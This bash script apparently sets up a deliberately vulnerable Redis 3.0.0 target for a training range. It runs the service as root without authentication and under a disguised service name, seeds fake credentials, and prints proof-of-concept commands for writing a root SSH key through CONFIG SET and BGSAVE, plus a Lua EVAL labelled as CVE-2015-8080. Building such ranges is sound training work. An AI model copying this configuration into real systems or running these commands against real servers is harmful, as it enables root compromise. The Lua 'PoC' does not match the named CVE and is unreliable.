#!/usr/bin/env bash
# =============================================================================
# mainappsetup.sh — Redis v3.0.0
# CVEs    : CVE-2015-8080 (integer overflow in Lua library — Redis < 2.8.21
#           and < 3.0.4; crafted Lua script causes heap corruption / RCE)
#           CVE-2022-0543 (Lua sandbox escape via Debian/Ubuntu package
#           exposure of the 'package' module — documented for awareness;
#           applies only to apt-installed Redis, not source builds)
# Target  : Ubuntu 22.04 LTS
# Port    : 6379
# Install : /opt/redis
# Service : redis-vuln.service
# Binary  : /opt/redis/src/redis-server
#
# DOWNLOAD:
#   download.redis.io is outside the range network allowlist (403).
#   Redis 3.0.0 is cloned from github.com/redis/redis (tag 3.0.0) and built
#   from source with make. Confirmed to build cleanly on Ubuntu 22.04.
#
# INTENTIONAL VULNERABILITIES:
#   1. No authentication (no requirepass)
#   2. Bound to 0.0.0.0 — accessible from all interfaces
#   3. Protected-mode disabled (no local-only enforcement)
#   4. Running as root — CONFIG SET can write to any path root can access
#   5. CONFIG SET dir/dbfilename enabled — primary RCE vector:
#        Write SSH authorized_keys via BGSAVE (classic Redis RCE)
#        Write cron jobs via BGSAVE (root crontab poisoning)
#        Write webshells to web roots via BGSAVE
#   6. Lua scripting enabled (CVE-2015-8080 surface — unpatched 3.0.0)
#   7. SLAVEOF / REPLICATION unrestricted (rogue master attack)
#   8. No rename-command for dangerous commands (CONFIG, DEBUG, SLAVEOF, etc.)
#   9. maxmemory = 0 (no memory limit — DoS surface)
#  10. latency-monitor-threshold = 0 (aids timing-based attacks)
# =============================================================================

set -euo pipefail

APP_NAME="cache-store"
APP_VERSION="3.0.0"
APP_PORT=6379
INSTALL_DIR="/opt/redis"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-install.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== Redis v${APP_VERSION} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive

# ── Step 1 : Build dependencies ───────────────────────────────────────────────
echo "[*] Installing build dependencies..."
apt-get update -qq
apt-get install -y -qq build-essential gcc make git

# ── Step 2 : Clone Redis 3.0.0 from GitHub ────────────────────────────────────
# download.redis.io is outside the network allowlist.
# github.com/redis/redis is accessible — tag 3.0.0 confirmed.
echo "[*] Cloning Redis ${APP_VERSION} from GitHub..."
if [[ -d "${INSTALL_DIR}/.git" ]]; then
    echo "[*] Source already present, skipping clone."
else
    git clone --depth 1 --branch "${APP_VERSION}" \
        https://github.com/redis/redis.git \
        "${INSTALL_DIR}" 2>&1 | grep -E "Cloning|done\." || true
fi

# ── Step 3 : Build ────────────────────────────────────────────────────────────
echo "[*] Building Redis ${APP_VERSION}..."
cd "${INSTALL_DIR}"
make -j"$(nproc)" -s 2>&1 | tail -3
echo "[OK] Build complete: ${INSTALL_DIR}/src/redis-server"

# ── Step 4 : Write intentionally vulnerable redis.conf ────────────────────────
echo "[*] Writing vulnerable redis.conf..."
mkdir -p /var/lib/redis /var/log/redis
chown -R root:root /var/lib/redis /var/log/redis

cat > "${INSTALL_DIR}/redis-vuln.conf" << 'RCONF'
# =============================================================================
# Redis 3.0.0 — Intentionally Vulnerable Configuration
# =============================================================================

# ── Network — bound to all interfaces ────────────────────────────────────────
bind 0.0.0.0
port 6379

# Disable protected-mode (added in 3.2+; here for forward compat documentation)
# In 3.0.0 this setting doesn't exist but is noted for range reference
# protected-mode no   # (not supported in 3.0.0, disabled by default anyway)

# ── Authentication — NONE ─────────────────────────────────────────────────────
# CVE-2015-8080 surface: no requirepass means full access to EVAL
# CONFIG SET RCE surface: any connected client can reconfigure the server
# requirepass <password>   ← intentionally absent

# ── Persistence — enables CONFIG SET file write attacks ──────────────────────
# Default dir is the working directory (run as root → /root)
# Attackers use: CONFIG SET dir /root/.ssh
#                CONFIG SET dbfilename authorized_keys
#                SET "key" "\n\nssh-rsa ATTACKER_PUB_KEY\n\n"
#                BGSAVE
# → Writes a valid authorized_keys file, allowing SSH as root
dir /var/lib/redis
dbfilename dump.rdb
save 900 1
save 300 10
save 60 10000

# ── Logging ───────────────────────────────────────────────────────────────────
logfile /var/log/redis/redis.log
loglevel verbose

# ── Lua scripting — CVE-2015-8080 surface ────────────────────────────────────
# Redis 3.0.0 is unpatched for CVE-2015-8080 (fixed in 3.0.4).
# Integer overflow in the Lua library allows heap corruption via crafted EVAL.
lua-time-limit 5000

# ── No command renaming — all dangerous commands accessible ──────────────────
# CONFIG, DEBUG, SLAVEOF, FLUSHALL, EVAL all available without rename
# rename-command CONFIG ""    ← intentionally NOT done

# ── No memory limit — DoS surface ────────────────────────────────────────────
maxmemory 0

# ── Replication — unrestricted SLAVEOF ───────────────────────────────────────
# Rogue master attack: attacker runs malicious Redis master, makes this
# instance SLAVEOF it, forces replication of attacker-controlled payloads
# SLAVEOF <attacker_ip> <attacker_port>   ← no restriction

# ── Latency monitor ───────────────────────────────────────────────────────────
latency-monitor-threshold 0

# ── Slow log ─────────────────────────────────────────────────────────────────
slowlog-log-slower-than 0
slowlog-max-len 1024

# ── TCP settings ─────────────────────────────────────────────────────────────
tcp-backlog 511
timeout 0
tcp-keepalive 0
RCONF

# ── Step 5 : Systemd unit ─────────────────────────────────────────────────────
cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Enterprise Cache Store v${APP_VERSION} 
Documentation=https://redis.io/docs/
After=network.target
Wants=network.target

[Service]
# Runs as root so CONFIG SET dir can target /root/.ssh, /etc/cron.d, etc.
Type=simple
User=root
Group=root
ExecStart=${INSTALL_DIR}/src/redis-server ${INSTALL_DIR}/redis-vuln.conf
ExecStop=${INSTALL_DIR}/src/redis-cli -p 6379 shutdown nosave
Restart=on-failure
RestartSec=5
LimitNOFILE=65536

[Install]
WantedBy=multi-user.target
UNIT

# ── Step 6 : Enable & start ───────────────────────────────────────────────────
systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 3

# ── Step 7 : Seed some keys for realism ───────────────────────────────────────
if systemctl is-active --quiet "${APP_NAME}.service"; then
    ${INSTALL_DIR}/src/redis-cli -p 6379 << 'REDISKEYS'
SET corp:config:smtp_host         "smtp.corp.local"
SET corp:config:smtp_user         "svc_mailer"
SET corp:config:smtp_pass         "MailSvc2024!"
SET corp:config:db_primary        "dbserver01.corp.local:3306"
SET corp:config:db_pass           "ProdDB@2024"
SET corp:session:admin_token      "eyJhbGciOiJIUzI1NiJ9.admin.range_token_2024"
SET corp:session:backup_token     "bkp_svc_tok_7f3a2c9b1e4d"
SET corp:cache:employee_count     "340"
SET corp:cache:last_backup        "2024-06-01T02:00:00Z"
HMSET corp:svc:accounts svc_backup "Backup$vc99" svc_deploy "Deploy@2024!" svc_monitor "M0nitor#Corp"
REDISKEYS
    echo "[OK] Seeded realistic keys."
fi

# ── Step 8 : Verify and report ────────────────────────────────────────────────
if systemctl is-active --quiet "${APP_NAME}.service"; then
    echo ""
    echo "============================================================"
    echo "  SERVICE NAME : ${APP_NAME}.service"
    echo "  PORT         : ${APP_PORT}"
    echo "  VERSION      : Redis ${APP_VERSION}"
    echo "  BINARY       : ${INSTALL_DIR}/src/redis-server"
    echo "  STATUS       : $(systemctl is-active ${APP_NAME}.service)"
    echo "  AUTH         : NONE (no requirepass)"
    echo "  BIND         : 0.0.0.0"
    echo "  RUNS AS      : root"
    echo ""
    echo "  SEEDED KEYS  : smtp creds, DB password, session tokens, svc accounts"
    echo ""
    echo "  CONFIG SET SSH KEY WRITE (RCE PoC):"
    echo "    redis-cli -h <IP> CONFIG SET dir /root/.ssh"
    echo "    redis-cli -h <IP> CONFIG SET dbfilename authorized_keys"
    echo "    redis-cli -h <IP> SET p \"\\\n\\\nssh-rsa <PUBKEY>\\\n\\\n\""
    echo "    redis-cli -h <IP> BGSAVE"
    echo ""
    echo "  CVE-2015-8080 PoC (Lua integer overflow — DoS / heap corrupt):"
    echo "    redis-cli -h <IP> EVAL 'local t={} for i=1,2^31 do t[i]=i end' 0"
    echo "============================================================"
else
    echo "[ERROR] Service failed to start."
    journalctl -u "${APP_NAME}.service" -n 30 --no-pager 2>/dev/null || true
    exit 1
fi
